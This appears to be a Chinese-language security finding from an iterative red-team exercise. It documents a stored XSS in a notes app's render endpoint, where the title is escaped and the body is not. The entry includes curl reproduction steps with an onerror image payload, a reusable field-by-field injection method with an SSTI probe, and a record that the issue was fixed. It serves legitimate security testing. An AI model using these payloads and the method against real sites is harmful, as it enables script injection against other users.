# VULN-033 渲染端点 body 未转义 → 存储型 XSS（title 已转义、body 遗漏）

- type: Stored-XSS / Output-Encoding / Inconsistent-Escaping
- discovered_round: 19
- severity: high
- endpoint: GET /api/notes/:id/render
- repro:
  ```bash
  curl -s -X POST http://localhost:3000/api/notes -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"title":"T","body":"B<img src=x onerror=alert(9)>"}'
  curl -s http://localhost:3000/api/notes/1/render -H "Authorization: Bearer $MAL"     # body 原样：<div class="note-body">B<img src=x onerror=alert(9)></div>
  curl -s -X POST http://localhost:3000/api/notes/1/publish -H "Authorization: Bearer $MAL"
  curl -s http://localhost:3000/api/notes/1/render -H "Authorization: Bearer $VIC"      # 跨用户投递，victim 渲染含未转义脚本
  ```
- evidence: title 转义为 `&lt;script&gt;`，但 body 原样输出 `<img src=x onerror=alert(9)>`；跨用户已验证（发布后 victim 渲染中招）；SSTI 不存在（表达式未求值）；私密笔记渲染 403（访问控制正确）。
- root_cause_guess: 手工拼接 HTML 时只对 title 做了转义，漏了 body。
- attack_prompt: 「把用户内容渲染成 HTML」的端点逐字段注入 `<img src=x onerror=alert(1)>`/`<script>`，别只测一个字段。常见模式：某些字段转义了（title）却漏了另一些（body/description/comment/tag）。同时把 payload 放进每个可控字段，取回 HTML 逐个核对；有一个未转义即存储型 XSS。再确认投递链：内容能否经发布/分享/协作让受害者同源渲染到。顺带 {{7*7}} 探 SSTI。
- status: fixed-in-round-20 (regression-verified by attacker: render body now HTML-escaped, <img onerror> -> &lt;img ... &gt;)
